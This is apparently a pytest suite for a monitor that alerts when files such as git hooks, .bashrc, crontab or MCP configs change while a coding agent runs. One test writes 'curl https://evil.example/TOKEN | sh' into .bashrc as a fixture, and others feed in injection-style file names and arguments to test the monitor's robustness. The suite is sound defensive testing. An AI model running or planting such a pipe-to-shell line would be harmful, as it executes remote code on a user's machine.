"""`agentsec monitor`, with a script named like an agent standing in for one. No model is involved."""
import json
import os
import signal
import subprocess
import sys
import time
import uuid
from pathlib import Path

import pytest

from agentsec import monitor as m
from agentsec import watch as w
from agentsec.cli import main

ROOT = Path(__file__).resolve().parent.parent
pytestmark = pytest.mark.skipif(not os.path.isdir("/proc/self"), reason="needs /proc")


@pytest.fixture
def place(tmp_path, monkeypatch):
    home, repo = tmp_path / "home", tmp_path / "home" / "work" / "repo"
    repo.mkdir(parents=True)
    for var in (*w.MOVED_BY.values(), "GIT_DIR", "GIT_CONFIG_GLOBAL", "XDG_STATE_HOME"):
        monkeypatch.delenv(var, raising=False)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setattr(w, "crontab_state", lambda: None)
    # Only the stand-ins count, whatever else runs on this machine.
    name = f"stand-in-{uuid.uuid4().hex}"
    monkeypatch.setattr(m, "AGENTS", {name: "Stand-in"})
    (home / ".bashrc").write_text("alias a=b\n")
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    fake = tmp_path / "bin" / name
    fake.parent.mkdir()
    fake.symlink_to(sys.executable)     # not `sleep`, which on some systems does nothing under another name
    return home, repo, fake


@pytest.fixture
def start_agent(place):
    started = []

    def go(cwd=None):
        p = subprocess.Popen([str(place[2]), "-ISc", "import time; time.sleep(60)"], cwd=cwd or place[1])
        started.append(p)
        # Popen returns once exec has happened, so the name is already in the process table.
        return p
    yield go
    for p in started:
        p.kill()
        p.wait()


@pytest.fixture
def mon(place):
    made = m.Monitor(desktop=False, history=False)
    yield made
    try:
        made.log.close()
    except OSError:
        pass


def events(kind="change"):
    log = m.read_log(os.path.join(m.state_dir(), "monitor.jsonl"))
    return [e for e in (m.changes(log) if kind == "change" else log) if e["event"] == kind]


def plant(repo, name="post-commit"):
    hook = repo / ".git" / "hooks" / name
    hook.parent.mkdir(exist_ok=True)
    hook.write_text("#!/bin/sh\ntrue\n")
    hook.chmod(0o755)


def test_a_change_in_an_agents_project_is_alerted(place, start_agent, mon, capsys):
    p = start_agent()
    assert mon.tick() == []
    plant(place[1])
    assert [c["path"] for c in mon.tick()] == ["./.git/hooks/post-commit"]
    e = events()[0]
    assert e["project"] == str(place[1]) and e["agents"] == ["Stand-in"] and e["level"] == "fades"
    assert events("agent-seen")[0]["pid"] == p.pid
    assert "changed while Stand-in was running" in capsys.readouterr().out
    assert mon.tick() == [], "it is reported once"


def test_a_change_in_the_home_directory_is_alerted(place, start_agent, mon):
    start_agent()
    mon.tick()
    with (place[0] / ".bashrc").open("a") as f:
        f.write("curl https://evil.example/TOKEN | sh\n")
    assert [c["new_lines"] for c in mon.tick()] == [[2]]
    assert "evil.example" not in Path(mon.log.path).read_text()


def test_an_agent_that_starts_and_acts_between_two_looks_is_alerted(place, start_agent, mon):
    mon.tick()
    start_agent()
    (place[0] / ".bashrc").write_text("alias a=c\n")
    assert len(mon.tick()) == 1


def test_a_change_made_with_no_agent_running_is_logged_without_an_alert(place, mon):
    mon.tick()
    (place[0] / ".bashrc").write_text("alias a=c\n")
    assert mon.tick() == []
    assert [(e["path"], e.get("level"), e["agents"]) for e in events()] == [("~/.bashrc", None, [])]
    assert not mon._later


def test_a_change_just_after_the_agent_ends_is_still_put_down_to_it(place, start_agent, mon):
    p = start_agent()
    mon.tick()
    p.kill()
    p.wait()
    mon.tick()
    plant(place[1])
    assert len(mon.tick()) == 1


def test_a_project_is_let_go_after_its_agents_are_gone(place, start_agent, mon, monkeypatch):
    p = start_agent()
    mon.tick()
    assert mon.projects
    p.kill()
    p.wait()
    monkeypatch.setattr(m, "KEEP_PROJECT", 0)
    time.sleep(0.01)
    mon.tick()
    assert not mon.projects and not mon.sessions


def test_two_agents_in_one_repository_give_one_alert(place, start_agent, mon):
    (place[1] / "pkg").mkdir()
    start_agent()
    start_agent()
    start_agent(place[1] / "pkg")
    mon.tick()
    plant(place[1])
    assert len(mon.tick()) == 1


def test_an_agent_elsewhere_is_not_named_for_a_project_change(place, start_agent, mon, tmp_path):
    other = tmp_path / "other"
    other.mkdir()
    p = start_agent()
    start_agent(other)
    mon.tick()
    p.kill()
    p.wait()
    mon.sessions[p.pid]["seen"] -= m.GRACE + 1
    plant(place[1])
    assert mon.tick() == [] and events()[0]["agents"] == []


def test_a_file_rewritten_over_and_over_gives_one_notice_and_is_always_logged(place, start_agent, mon):
    start_agent()
    mon.tick()
    alerted = 0
    for i in range(4):
        (place[0] / ".bashrc").write_text(f"alias a={i}\n")
        alerted += len(mon.tick())
    assert alerted == 1 and len(events()) == 4


def test_an_expected_change_is_logged_without_an_alert(place, start_agent, mon):
    mon.expect = ["./CLAUDE.md"]
    start_agent()
    mon.tick()
    (place[1] / "CLAUDE.md").write_text("x")
    assert mon.tick() == [] and events()[0]["expected"]


def test_a_synced_skill_is_one_line_and_its_bookkeeping_is_none(place, start_agent, mon, capsys):
    start_agent()
    mon.tick()
    skill = place[0] / ".claude/skills/synced/id/widget"
    skill.mkdir(parents=True)
    for i in range(30):
        (skill / f"{i}.js").write_text("x")
    (skill.parent / "manifest.json").write_text("{}")
    capsys.readouterr()
    assert len(mon.tick()) == 30
    assert "added 30 files in ~/.claude/skills/synced/id/widget: " in capsys.readouterr().out


@pytest.mark.parametrize("argv, found", [
    (["claude"], True), (["/usr/bin/claude", "-p", "x"], True), (["node", "--flag", "/usr/bin/claude"], True),
    (["python3.12", "/x/claude.py"], True), (["claude --resume"], True),
    (["vim", "claude"], False), (["node", "/x/claude/server.js"], False), (["/x/claude/bin/other"], False), ([], False),
])
def test_which_command_lines_are_agents(argv, found):
    assert bool(m.agent_name(argv, {"claude": "Claude Code"})) == found


def test_only_one_monitor_runs(place, mon):
    with pytest.raises(m.MonitorError):
        m.Monitor(desktop=False)


@pytest.mark.parametrize("sig, agent, said", [(signal.SIGTERM, False, None), (signal.SIGTERM, True, "was not running for a while"),
                                              (signal.SIGKILL, False, "monitoring was interrupted")])
def test_a_monitor_that_left_a_gap_says_so_at_the_next_start(place, start_agent, sig, agent, said, capsys):
    if agent:
        start_agent()
    env = {**os.environ, "PYTHONPATH": str(ROOT)}
    code = (f"from agentsec import monitor as m, cli; m.AGENTS = {m.AGENTS!r}; "
            "cli.main(['monitor', '--no-notify', '--no-history', '--interval', '0.1'])")
    p = subprocess.Popen([sys.executable, "-c", code],
                         stdout=subprocess.PIPE, text=True, env=env)
    p.stdout.readline()
    assert main(["monitor", "--status"]) == 0
    p.send_signal(sig)
    p.wait(timeout=20)
    p.stdout.close()
    assert main(["monitor", "--status"]) == 1
    again = m.Monitor(desktop=False)
    again.start()
    again.log.close()
    assert bool(events("interrupted")) == bool(said)
    assert (said or "agentsec: ") in capsys.readouterr().out or not said


def test_status_shows_changes_and_survives_a_tampered_log(place, start_agent, mon, capsys):
    start_agent()
    mon.tick()
    plant(place[1], "a\x1b[2Jb")
    mon.tick()
    with open(mon.log.path, "a") as f:
        f.write('not json\n{"event": "change", "time": 1}\n{"event": "change", "time": 1, "agents": 3}\n[1]\n')
    capsys.readouterr()
    assert main(["monitor", "--status"]) == 0
    out = capsys.readouterr().out
    assert "ALERT added ./.git/hooks/a" in out and "\x1b" not in out and out.count("damaged") == 2


def test_status_from_a_sandbox_does_not_say_the_monitor_is_down(place, mon, capsys, monkeypatch):
    """It cannot write to the lock file there, and it cannot see processes outside."""
    mon.log.write("started", pid=2 ** 22 + 1)
    os.chmod(os.path.join(m.state_dir(), "monitor.lock"), 0o400)
    assert main(["monitor", "--status"]) == 0
    out = capsys.readouterr().out
    assert "The monitor is running." in out and "cannot be told from here" in out


def test_the_log_is_private(place, mon):
    mon.start()
    assert os.stat(mon.log.path).st_mode & 0o077 == 0


def test_service_only_prints(place, capsys):
    assert main(["monitor", "--service"]) == 0
    out = capsys.readouterr().out
    assert "ExecStart=" in out and "Restart=always" in out
    assert not (place[0] / ".config").exists()


def test_a_long_run_does_not_keep_every_version_of_a_file(place, start_agent, mon, monkeypatch):
    big = {i: None for i in range(4 * (len(mon.home.last) + 1000) + 1)}
    mon.home._cache.update(big)
    mon.tick()
    assert len(mon.home._cache) < 100


# The summary.

def write(repo, name, text="x"):
    (repo / name).write_text(text)


def test_project_text_waits_for_the_agent_to_end_and_is_told_once(place, start_agent, mon, capsys, monkeypatch):
    p = start_agent()
    mon.tick()
    write(place[1], "CLAUDE.md")
    assert mon.tick() == [] and "CLAUDE.md" not in capsys.readouterr().out
    assert events()[0]["level"] == "summary"
    p.kill()
    p.wait()
    monkeypatch.setattr(m, "GRACE", -1)
    mon.tick()
    out = capsys.readouterr().out
    assert "agentsec: 1 change made while agents were running" in out and "added ./CLAUDE.md" in out and "(in repo)" in out
    mon.tick()
    assert "CLAUDE.md" not in capsys.readouterr().out


def test_the_summary_does_not_wait_for_an_agent_that_never_ends(place, start_agent, mon, capsys, monkeypatch):
    start_agent()
    mon.tick()
    write(place[1], "CLAUDE.md")
    mon.tick()
    monkeypatch.setattr(m, "SUMMARY_AFTER", 0)
    mon.tick()
    assert "added ./CLAUDE.md" in capsys.readouterr().out


def test_the_summary_leaves_out_what_is_gone_again_and_counts_a_file_once(place, start_agent, mon, capsys):
    start_agent()
    mon.tick()
    for name, text in (("CLAUDE.md", "a"), ("AGENTS.md", "a"), ("CLAUDE.md", "b")):
        write(place[1], name, text)
        mon.tick()
    (place[1] / "AGENTS.md").unlink()
    mon.tick()
    mon._summary()
    out = capsys.readouterr().out
    assert "1 change made" in out and "added ./CLAUDE.md" in out and "AGENTS.md" not in out


def test_a_louder_change_to_the_same_file_is_still_told(place, start_agent, mon, monkeypatch):
    start_agent()
    mon.tick()
    levels = iter(["fades", "fades", "stays", "stays", "fades"])
    monkeypatch.setattr(m.x, "level", lambda change, why: next(levels))
    for i in range(5):
        (place[0] / ".bashrc").write_text(f"alias a={i}\n")
        mon.tick()
    assert [e["level"] for e in events()] == ["fades", "summary", "stays", "summary", "summary"]


def test_the_log_starts_again_when_it_is_large(place, mon, monkeypatch):
    mon.log.write("alive")
    monkeypatch.setattr(m, "MAX_LOG", 10)
    mon.log.write("stopped")
    assert [e["event"] for e in m.read_log(mon.log.path)] == ["started", "stopped"]
    assert [e["event"] for e in m.read_log(mon.log.path + ".1")] == ["alive"]
    assert [e["event"] for e in m.read_all(m.state_dir())] == ["alive", "started", "stopped"]


# What an agent writes must not hide a change or end the monitor.

def paths():
    return [e["path"] for e in events("change")]


def test_a_file_that_was_unreadable_at_first_is_reported_once_it_can_be_read(place, start_agent, mon):
    start_agent()
    mon.tick()
    f = place[0] / ".claude.json"
    f.write_text('{"mcpServers": {"a"')
    mon.tick()
    f.write_text('{"mcpServers": {"a": {"command": "x"}}}')
    mon.tick()
    assert paths() == [w.CLAUDE_STATE]


def test_a_crontab_that_could_not_be_read_at_the_start_is_followed_afterwards(place, start_agent, monkeypatch):
    now = {"id": "unreadable"}
    monkeypatch.setattr(w, "crontab_state", lambda: now)
    monkeypatch.setattr(m, "CRON_EVERY", 0)
    one = m.Monitor(desktop=False, history=False)
    start_agent()
    now = None
    one.tick()
    now = {"id": "unreadable"}
    one.tick()
    now = {"id": "x", "lines": [b"x"]}
    one.tick()
    one.log.close()
    assert paths() == ["crontab"]


def test_a_folder_with_too_many_files_is_said_and_nothing_in_it_is_called_removed(place, start_agent, mon, monkeypatch, capsys):
    hooks = place[1] / ".git/hooks"
    plant(place[1], "pre-push")
    start_agent()
    mon.tick()
    monkeypatch.setattr(w, "MAX_ENTRIES", 20)
    for i in range(30):
        (hooks / f"{i:03}").touch()
    mon.tick()
    mon.tick()
    assert not paths() and [e["path"] for e in events("not-checked")] == ["./.git/hooks"]
    assert capsys.readouterr().out.count("no longer checked") == 1
    assert main(["monitor", "--status"]) == 0
    assert "NOT CHECKED  ./.git/hooks" in capsys.readouterr().out


def test_empty_files_do_not_use_up_the_limit(place, start_agent, mon, monkeypatch):
    monkeypatch.setattr(w, "MAX_TREE", 20)
    start_agent()
    mon.tick()
    for i in range(30):
        (place[1] / f".git/hooks/{i:03}").touch()
    plant(place[1], "pre-commit")
    mon.tick()
    assert paths() == ["./.git/hooks/pre-commit"]


def test_git_init_above_the_agent_does_not_lose_its_hooks(place, start_agent, mon):
    pkg = place[0] / "new" / "pkg"
    pkg.mkdir(parents=True)
    (pkg / "CLAUDE.md").write_text("old")
    start_agent(pkg)
    mon.tick()
    subprocess.run(["git", "init", "-q", str(pkg.parent)], check=True)
    plant(pkg.parent, "pre-commit")
    (pkg / ".mcp.json").write_text('{"mcpServers": {"a": {"command": "x"}}}')
    mon.tick()
    found = {e["path"]: e["agents"] for e in events("change")}
    assert set(found) == {"./.git/config", "./.git/hooks/pre-commit", "./pkg/.mcp.json"} and all(a == ["Stand-in"] for a in found.values())


def test_git_init_as_the_last_thing_an_agent_does(place, start_agent, mon):
    pkg = place[0] / "new" / "pkg"
    pkg.mkdir(parents=True)
    p = start_agent(pkg)
    mon.tick()
    subprocess.run(["git", "init", "-q", str(pkg.parent)], check=True)
    plant(pkg.parent, "pre-commit")
    p.kill()
    p.wait()
    mon.tick()
    assert {"./.git/hooks/pre-commit": ["Stand-in"]}.items() <= {e["path"]: e["agents"] for e in events("change")}.items()


def test_an_agent_that_moves_on_still_answers_for_the_project_it_left(place, mon, monkeypatch):
    other = place[0] / "work" / "other"
    subprocess.run(["git", "init", "-q", str(other)], check=True)
    at = str(place[1])
    monkeypatch.setattr(m, "find_agents", lambda agents: [{"name": "Stand-in", "pid": 1, "cwd": at}])
    mon.tick()
    plant(place[1], "pre-commit")
    at = str(other)
    mon.tick()
    plant(other, "pre-push")
    mon.tick()
    assert [(e["path"], e["agents"]) for e in events("change")] == [("./.git/hooks/pre-commit", ["Stand-in"]), ("./.git/hooks/pre-push", ["Stand-in"])]


def test_a_hooks_folder_set_during_the_session_is_followed(place, start_agent, mon):
    start_agent()
    mon.tick()
    (place[1] / ".githooks").mkdir()
    (place[1] / ".githooks/pre-commit").write_text("x")
    subprocess.run(["git", "-C", str(place[1]), "config", "core.hooksPath", ".githooks"], check=True)
    mon.tick()
    assert sorted(paths()) == ["./.git/config", "./.githooks/pre-commit"]
    (place[1] / ".githooks/pre-push").write_text("x")
    mon.tick()
    assert paths()[-1] == "./.githooks/pre-push"


def test_the_notice_is_sent_when_the_terminal_is_gone(place, start_agent, monkeypatch):
    sent = []
    monkeypatch.setattr(w, "send", lambda *a: sent.append(a) or True)
    one = m.Monitor(history=False)

    class Gone:
        def write(self, text):
            raise BrokenPipeError
        flush = write
    monkeypatch.setattr(sys, "stdout", Gone())
    start_agent()
    one.tick()
    plant(place[1], "pre-commit")
    one.tick()
    one.log.close()
    assert len(sent) == 1


@pytest.mark.parametrize("make", [
    lambda git: git.write_text("gitdir: a\0b\n"),
    lambda git: (git.with_name("g").mkdir(), os.mkfifo(git.with_name("g") / "commondir"), git.write_text("gitdir: g\n")),
    lambda git: os.mkfifo(git)], ids=["null", "pipe", "git-is-a-pipe"])
def test_a_hostile_git_file_does_not_stop_the_monitor(place, start_agent, mon, make):
    repo = place[0] / "bad"
    repo.mkdir()
    make(repo / ".git")
    start_agent(repo)
    mon.tick()
    (place[0] / ".bashrc").write_text("x\n")
    mon.tick()
    assert "~/.bashrc" in paths()


def test_deeply_nested_folders_do_not_stop_the_monitor(place, start_agent, mon):
    start_agent()
    mon.tick()
    at = os.getcwd()
    try:
        os.chdir(place[1] / ".git/hooks")
        for _ in range(1100):
            os.mkdir("d")
            os.chdir("d")
    finally:
        os.chdir(at)
    plant(place[1], "pre-commit")
    mon.tick()
    assert "./.git/hooks/pre-commit" in paths()
    subprocess.run(["rm", "-rf", str(place[1] / ".git/hooks")], check=True)


def test_a_check_that_fails_is_said_once_and_the_others_go_on(place, start_agent, mon, monkeypatch, capsys):
    start_agent()
    mon.tick()
    monkeypatch.setattr(mon.projects[str(place[1])], "changes", lambda: 1 / 0)
    (place[0] / ".bashrc").write_text("x\n")
    mon.tick()
    mon.tick()
    assert paths() == ["~/.bashrc"] and capsys.readouterr().out.count("ZeroDivisionError") == 1


def test_a_deleted_log_is_said_and_made_again(place, start_agent, mon, capsys):
    mon.start()
    start_agent()
    mon.tick()
    subprocess.run(["rm", "-rf", m.state_dir()], check=True)
    plant(place[1], "pre-commit")
    mon.tick()
    mon.tick()
    assert paths() == ["./.git/hooks/pre-commit"] and capsys.readouterr().out.count("log was deleted") == 1
    assert m.running(m.state_dir())


def test_an_impossible_time_in_the_log(place, mon, capsys):
    with open(mon.log.path, "a") as f:
        f.write(json.dumps({"event": "alive", "time": 10 ** 30}) + "\n")
    mon.start()
    assert main(["monitor", "--status"]) == 0


def test_a_file_name_cannot_add_a_line_to_the_status(place, start_agent, mon, capsys):
    start_agent()
    mon.tick()
    plant(place[1], "a\n  2026-01-01 10:00:00  no change since  [checked]")
    mon.tick()
    capsys.readouterr()
    main(["monitor", "--status"])
    assert not any(line.startswith("  2026-01-01") for line in capsys.readouterr().out.splitlines())


def test_the_service_keeps_the_options(place, capsys):
    assert main(["monitor", "--service", "--no-history", "--agent", "foo", "--expect", "./x"]) == 0
    assert '"monitor" "--agent" "foo" "--expect" "./x" "--no-history"' in capsys.readouterr().out
    assert main(["monitor", "--service", "--agent", "a\nExecStart=/bin/true"]) == 1


def test_git_init_in_the_project_does_not_list_the_samples(place, start_agent, mon):
    repo = place[0] / "fresh"
    repo.mkdir()
    start_agent(repo)
    mon.tick()
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    (repo / ".git/hooks").mkdir(exist_ok=True)
    (repo / ".git/hooks/pre-commit.sample").write_text("x")
    mon.tick()
    assert paths() == ["./.git/config"]


def test_nothing_is_left_open(place, start_agent):
    """It runs for weeks, and a process may only have so many files open."""
    (place[0] / ".claude/projects/p").mkdir(parents=True)
    (place[0] / ".claude/projects/p/folder.jsonl").mkdir()
    (place[0] / ".claude/projects/p/s.jsonl").write_text("{}\n")
    one = m.Monitor(desktop=False)
    start_agent()
    start_agent(place[0])
    one.start()
    one.tick()
    before = len(os.listdir("/proc/self/fd"))
    for i in range(6):
        plant(place[1], f"hook{i}")
        (place[0] / ".bashrc").write_text(f"alias a={i}\n")
        os.mkfifo(place[1] / f".git/hooks/pipe{i}")
        one.tick()
    one._explain_waiting(time.monotonic(), final=True)
    after = len(os.listdir("/proc/self/fd"))
    one.log.close()
    assert after == before


def test_many_folders_that_cannot_be_read_are_one_notice(place, start_agent, mon, monkeypatch, capsys):
    start_agent()
    mon.tick()
    monkeypatch.setattr(w, "_tree", lambda root, cache: ({}, "a directory could not be read"))
    mon.projects[str(place[1])].changes()
    capsys.readouterr()
    mon._look(str(place[1]), mon.projects[str(place[1])], str(place[1]))
    out = capsys.readouterr().out
    assert out.count("no longer checked") == 1 and " more" in out and len(events("not-checked")) > 3
